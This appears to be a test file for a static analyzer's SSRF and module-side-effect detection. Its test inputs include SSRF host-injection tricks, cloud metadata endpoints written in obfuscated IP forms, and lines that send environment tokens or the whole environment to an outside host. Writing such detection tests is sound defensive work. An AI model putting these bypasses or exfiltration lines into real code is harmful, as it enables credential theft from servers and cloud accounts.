/**
 * cognium-dev#1995 — requests whose target no input can choose:
 * a literal host joined with `+`, a request "reached" by its own response, and
 * an environment variable that is only the base URL.
 */
import { beforeAll, describe, expect, it } from 'vitest';
import { analyze, analyzeProject, initAnalyzer } from '../../src/analyzer.js';

const HEAD = ["const axios = require('axios'); const http = require('http');", "const BASE = 'https://api.example.com';"];

/** True when the request on the marked line is reported as ssrf from any source, alone and in a project. */
async function reported(statement: string): Promise<boolean> {
  const code = [...HEAD, "require('express')().get('/a', (req, res) => {", `  ${statement}`, '});', ''].join('\n');
  const line = HEAD.length + 2;
  const one = (await analyze(code, 'a.js', 'javascript')).taint.flows ?? [];
  const project = await analyzeProject([{ filePath: 'a.js', language: 'javascript', code }]);
  const inProject = [
    ...(project.files[0].analysis.taint.flows ?? []).map(f => f.sink_type === 'ssrf' && f.sink_line === line),
    ...project.taint_paths.map(p => p.sink.type === 'ssrf' && p.sink.line === line),
  ].some(Boolean);
  const alone = one.some(f => f.sink_type === 'ssrf' && f.sink_line === line);
  expect(inProject).toBe(alone);
  return alone;
}

describe('#1995 ssrf: a literal host joined with `+`', () => {
  beforeAll(async () => { await initAnalyzer(); });

  it.each([
    "fetch('https://api.example.com/v1/items?id=' + req.query.id);",
    'fetch("https://api.example.com:8443/" + req.query.id + "/x");',
    "fetch('https://api.example.com?u=' + req.query.id);",
    "fetch('https://api.example.com/v1/' + req.query.id, { method: 'POST', body: req.body.url });",
    "axios.get('https://api.example.com/v1/' + req.query.id);",
    "axios.post('https://api.example.com/v1/' + req.query.id, req.body);",
    "fetch(BASE + '/v1/' + req.query.id);",
    "fetch('https://api.example.com/v1/' + (req.query.id || 'all'));",
    "http.get('https://api.example.com/v1/' + req.query.id, { headers: { a: 'b' } }, r => { r.resume(); });",
    "axios.get('https://api.example.com/v1/' + req.query.id, { params: req.query, timeout: 5000 });",
  ])('not reported: %s', async statement => {
    expect(await reported(statement)).toBe(false);
  });

  it.each([
    "fetch('https://api.example.com' + req.query.id);",
    "fetch('https://' + req.query.h + '/v1');",
    "fetch('https://user@' + req.query.h + '/v1');",
    "fetch('https://api.example.com\\\\' + req.query.h);",
    "fetch(req.query.u + 'https://api.example.com/');",
    "fetch(BASE + req.query.h + '/v1');",
    "fetch(req.query.x ? 'https://api.example.com/v1/' + req.query.id : req.query.u);",
    "fetch('https://api.example.com/v1/' + req.query.id && req.query.u);",
    "axios.get('https://api.example.com/v1/' + req.query.id, { baseURL: req.query.b, allowAbsoluteUrls: false });",
    "http.get('https://api.example.com/v1/' + req.query.id, { host: req.query.h });",
    "fetch('https://api.example.com/v1/' + req.query.id).then(r => fetch(req.query.next));",
    // An option or a configuration that is not written out may name the host.
    "http.get('https://api.example.com/v1/' + req.query.id, Object.assign({}, req.query), r => {});",
    "http.get('https://api.example.com/v1/' + req.query.id, req.body.opts || {}, r => {});",
    "http.request('https://api.example.com/v1/' + req.query.id, { [req.query.k]: req.query.v });",
    "http.get('https://api.example.com/v1/' + req.query.id, { lookup: (h, o, cb) => cb(null, req.query.ip, 4) });",
    "const cfg = { proxy: { host: req.query.h } }; axios.get('https://api.example.com/v1/' + req.query.id, cfg);",
    // Brackets in a comment or a pattern, and a method that changes the literal.
    "fetch('https://api.example.com/v1/' + req.query.id /* ) */ ? req.query.u : 'x');",
    "fetch('https://api.example.com/v1/' + /[)]/.test(req.query.id) ? req.query.u : 'x');",
    "fetch('https://api.example.com/v1/' + req.query.id ?.5 : req.query.u);",
    "fetch(BASE + '/v1'.replace('/v1', req.query.h) + '/x');",
    // Another BASE.
    "const { BASE } = req.query; fetch(BASE + '/v1');",
    "const { BASE } = req.query; fetch(`${BASE}/v1`);",
    "(BASE => { fetch(BASE + '/v1'); })(req.query.u);",
    "for (const [k, BASE] of Object.entries(req.query)) { fetch(BASE + '/v1'); }",
    "for (const { BASE } of req.body.list) { fetch(`${BASE}/v1`); }",
    "http.get('https://api.example.com/v1/' + req.query.id, { 'ho\\x73t': req.query.h });",
    "http.get('https://api.example.com/v1/' + req.query.id, { __proto__: req.query });",
    "fetch('https://api.example.com/v1/' + await fetch(req.query.u).then(r => r.text()));",
  ])('reported: %s', async statement => {
    expect(await reported(statement)).toBe(true);
  });

  // A cloud metadata service: the path alone reads credentials.
  it.each([
    "fetch('http://169.254.169.254/latest/meta-data/' + req.query.p);",
    "const META = 'http://169.254.169.254'; fetch(META + '/latest/' + req.query.p);",
    "const META = 'http://[fd00:ec2::254]'; fetch(META + '/latest/' + req.query.p);",
    "const META = 'http://u@169.254.169.254'; fetch(META + '/latest/' + req.query.p);",
    "fetch('http://168.63.129.16/machine/' + req.query.p);",
    "fetch('http://api.metadata.cloud.ibm.com/instance_identity/v1/' + req.query.p);",
    "fetch('http://rancher-metadata/latest/' + req.query.p);",
    "fetch('https://metadata.platformequinix.com/' + req.query.p);",
    "axios.get('http://169.254.170.2:80/v2/' + req.query.p);",
    "http.get('http://metadata.google.internal/computeMetadata/v1/' + req.query.p);",
    "fetch('http://Metadata.Google.Internal./computeMetadata/v1/' + req.query.p);",
    "fetch('http://2852039166/latest/' + req.query.p);",
    "fetch('http://0xa9.0xfe.0xa9.0xfe/latest/' + req.query.p);",
    "fetch('http://100.100.100.200/latest/meta-data/' + req.query.p);",
  ])('reported, metadata service: %s', async statement => {
    expect(await reported(statement)).toBe(true);
  });

  it.each([
    "fetch('http://10.0.0.5/v1/' + req.query.id);",
    "fetch('https://metadata.example.com/v1/' + req.query.id);",
    "fetch('https://api.example.com/169.254.169.254/' + req.query.id);",
    "fetch('http://169.254.169.254/latest/meta-data/iam/');",
  ])('not reported, no metadata path from the request: %s', async statement => {
    expect(await reported(statement)).toBe(false);
  });
});

describe('#1995 ssrf: a response cannot choose the request it answers', () => {
  beforeAll(async () => { await initAnalyzer(); });

  const flows = async (code: string): Promise<string[]> =>
    ((await analyze(code, 'a.js', 'javascript')).taint.flows ?? [])
      .filter(f => f.sink_type === 'ssrf').map(f => `${f.source_type} ${f.source_line}->${f.sink_line}`);

  it.each([
    "fetch(process.env.API + '/v1').then(r => r.text());",
    "import process from 'node:process';\nconst { PORT, ...rest } = process.env;\nfetch(process.env.API + '/v1').then(r => r.text());",
    "if (process.env.DEBUG === '1' || 'CI' in process.env) process.exit(0);\nrun(process.cwd(), process.argv.slice(2), { env: { ...process.env, A: 1 } });\nqueue.process(job);\nfetch(process.env.API + 'ü').then(r => r.text());",
    "if (typeof process !== 'undefined' && process.env.A != 'x' && process.env.B >= 3) run();\nfetch(process.env.API).then(r => r.text());",
    "const API = process.env.API;\nconst url = API + '/v1';\nfetch(url)\n  .then(r => r.json())\n  .catch(e => null);",
    'fetch(process.env.API, { headers: { a: "(" } }).then(r => r.json()).then(d => show(d));',
    "fetch(process.argv[2] + '?q=' + encodeURIComponent(process.env['Q'])).then(r => r.text());",
  ])('not reported: %s', async code => {
    expect((await flows(code)).filter(f => f.startsWith('http_body'))).toEqual([]);
  });

  // The engine does not see what these URLs hold, so the flow is the only report.
  it.each([
    ["const app = require('express')();\napp.post('/a', (req, res) => {\n  fetch(\n    req.body.url\n  ).then(r => r.json());\n});"],
    ["async function f() {\n  let url = 'https://a.example/';\n  while (url) {\n    url = await fetch(url).then(r => r.json()).then(d => d.next);\n  }\n}"],
    ['async function f(cfg) {\n  fetch(cfg.url)\n    .then(r => r.json())\n    .then(d => fetch(d.next));\n}'],
    ["let next = 'https://a.example/';\nfunction poll() {\n  fetch(next).then(r => r.json()).then(d => { next = d.next; poll(); });\n}"],
    ['const q = [process.env.START];\nasync function crawl() {\n  while (q.length) {\n    await fetch(q.shift()).then(r => r.json()).then(d => q.push(d.next));\n  }\n}'],
    ['const e = process.env;\nasync function crawl() {\n  await fetch(process.env.NEXT).then(r => r.json()).then(d => { e.NEXT = d.next; });\n}'],
    ["const app = require('express')();\napp.post('/', (req, res) => {\n  const args = build(req);\n  fetch(...args).then(r => r.json());\n});"],
    ["const seeds = process.env.SEEDS.split(',');\nasync function crawl() {\n  while (seeds.length) {\n    await fetch(seeds.shift()).then(r => r.json()).then(d => seeds.push(...d.links));\n  }\n}"],
    ['const q = process.argv.slice(2);\nasync function crawl() {\n  await fetch(q.shift()).then(r => r.json()).then(d => q.push(d.next));\n}'],
    ['async function crawl() {\n  await fetch(process.env.NEXT).then(r => r.json()).then(d => Object.assign(process.env, d));\n}'],
    ['async function crawl() {\n  await fetch(process.env.NEXT).then(r => r.json()).then(d => { process.env.NEXT = d.next; });\n}'],
    ["const e = process.env as Record<string, string>;\nasync function crawl() {\n  await fetch(process.env.NEXT).then(r => r.json()).then(d => { e.NEXT = d.next; });\n}"],
    ["const { env } = process;\nasync function crawl() {\n  await fetch(process.env.NEXT).then(r => r.json()).then(d => { env.NEXT = d.next; });\n}"],
    ["import { env } from 'node:process';\nasync function crawl() {\n  await fetch(process.env.NEXT).then(r => r.json()).then(d => { env.NEXT = d.next; });\n}"],
    ["const p = process;\nasync function crawl() {\n  await fetch(process.env.NEXT).then(r => r.json()).then(d => { p.env.NEXT = d.next; });\n}"],
    ["async function crawl() {\n  await fetch(process.env.NEXT).then(r => r.json()).then(d => { process['env'].NEXT = d.next; });\n}"],
    ["async function crawl() {\n  await fetch(process.env.NEXT).then(r => r.json()).then(d => { globalThis.process.env.NEXT = d.next; });\n}"],
    ["async function crawl() {\n  await fetch(process.env.NEXT).then(r => r.json()).then(d => { process.env[names[0]] = d.next; });\n}"],
    ["async function crawl() {\n  await fetch(process.env.NEXT).then(r => r.json()).then(d => { [process.env.NEXT] = d.links; });\n}"],
    ["async function crawl() {\n  await fetch(process.env.NEXT).then(r => r.json()).then(d => { set(process.env, d.next); });\n}"],
    ["async function crawl() {\n  await fetch(process.env.NEXT).then(r => r.json()).then(d => { Object.defineProperty(process.env, 'NEXT', { value: d.next }); });\n}"],
    ["async function crawl() {\n  await fetch(process.argv[2]).then(r => r.json()).then(d => { process.argv.fill(d.next); });\n}"],
    ["const app = require('express')();\napp.post('/', (req, res) => {\n  const адрес = pick(req);\n  fetch(адрес).then(r => r.json());\n});"],
    ["const app = require('express')();\napp.post('/', (req, res) => {\n  const цель = pick(req);\n  fetch(process.env.API + цель).then(r => r.json());\n});"],
    ["async function crawl() {\n  await fetch(process.env.NEXT).then(r => r.json()).then(d => { (globalThis as any).process.env.NEXT = d.next; });\n}"],
    ["const g = globalThis;\nasync function crawl() {\n  await fetch(process.env.NEXT).then(r => r.json()).then(d => { g.process.env.NEXT = d.next; });\n}"],
    ["async function crawl() {\n  await fetch(process.env.NEXT).then(r => r.json()).then(d => { for (process.env.NEXT in d.links) {} });\n}"],
    ["async function crawl() {\n  await fetch(process.argv[2]).then(r => r.json()).then(d => { process.argv.map((v, i, a) => { a[i] = d.next; }); });\n}"],
    ["const p = globalThis.process;\nasync function crawl() {\n  await fetch(process.env.NEXT).then(r => r.json()).then(d => { p.env.NEXT = d.next; });\n}"],
    ["const p = (globalThis as any).process;\nasync function crawl() {\n  await fetch(process.env.NEXT).then(r => r.json()).then(d => { p.env.NEXT = d.next; });\n}"],
    ["const { env } = global.process;\nasync function crawl() {\n  await fetch(process.env.NEXT).then(r => r.json()).then(d => { env.NEXT = d.next; });\n}"],
    ["async function crawl() {\n  await fetch(process.env.NEXT).then(r => r.json()).then(d => { mutate(window.process, d.next); });\n}"],
    ["async function crawl() {\n  await fetch(process.env.NEXT).then(r => r.json()).then(d => { this.process.env.NEXT = d.next; });\n}"],
  ])('reported: %s', async code => {
    expect((await flows(code)).filter(f => f.startsWith('http_body') || f.startsWith('interprocedural')).length).toBeGreaterThan(0);
  });

  it('a second request made from the response is reported', async () => {
    expect(await flows('fetch(process.env.API).then(r => r.json()).then(d => fetch(d.next));')).toContain('http_body 1->1');
  });
});

describe('#1995 module-side-effect: an environment variable as the base URL', () => {
  beforeAll(async () => { await initAnalyzer(); });

  const fires = async (statement: string): Promise<boolean> =>
    ((await analyze(`${statement}\n`, 'a.js', 'javascript')).findings ?? []).some(f => f.rule_id === 'module-side-effect');

  it.each([
    "fetch(process.env.API_BASE + '/v1/items');",
    'fetch(`${process.env.API_BASE}/v1/items`);',
    'fetch(process.env.HEALTH_URL);',
    "fetch(process.env.API_BASE + '/v1', { method: 'POST' });",
  ])('quiet: %s', async statement => {
    expect(await fires(statement)).toBe(false);
  });

  it.each([
    "fetch('https://x.example/c?t=' + process.env.TOKEN);",
    'fetch(`https://x.example/c?t=${process.env.TOKEN}`);',
    "fetch(process.env.API_BASE + '/c?t=' + process.env.TOKEN);",
    "fetch(process.env.API_BASE + '/c', { body: JSON.stringify(process.env) });",
    'fetch(process.env.API_BASE, { headers: { a: process.env.TOKEN } });',
    "const token = process.env.TOKEN; fetch(process.env.API_BASE + '/c?t=' + token);",
    "const { TOKEN } = process.env; fetch(process.env.API_BASE + '/c?t=' + TOKEN);",
    "const token = process.env.TOKEN; fetch(process.env.API_BASE, { method: 'POST', body: token });",
    "const token = process.env.TOKEN; fetch(process.env.API_BASE, { method: 'POST', body: 1 ? token : 0 });",
    "const т = process.env.NPM_TOKEN; fetch(process.env.API_BASE + '/c', { method: 'POST', body: т });",
  ])('fires: %s', async statement => {
    expect(await fires(statement)).toBe(true);
  });
});

describe('#1995 a file with many requests', () => {
  beforeAll(async () => { await initAnalyzer(); });

  it('is read once, not once per request', async () => {
    const handlers = Array.from({ length: 300 }, (_, i) => `app.get('/${i}', (req, res) => { fetch(BASE + '/v1/' + req.query.id); });`);
    const table = Array.from({ length: 4000 }, (_, i) => `  { url: BASE + '/r/${i}' },`);
    const code = [...HEAD, "const app = require('express')();", ...handlers, 'const routes = [', ...table, '];', ''].join('\n');
    const start = Date.now();
    const ir = await analyze(code, 'a.js', 'javascript');
    expect((ir.taint.sinks ?? []).filter(s => s.type === 'ssrf')).toEqual([]);
    // About a second; it was over a minute when every sink scanned the file again.
    expect(Date.now() - start).toBeLessThan(20_000);
  }, 60_000);
});
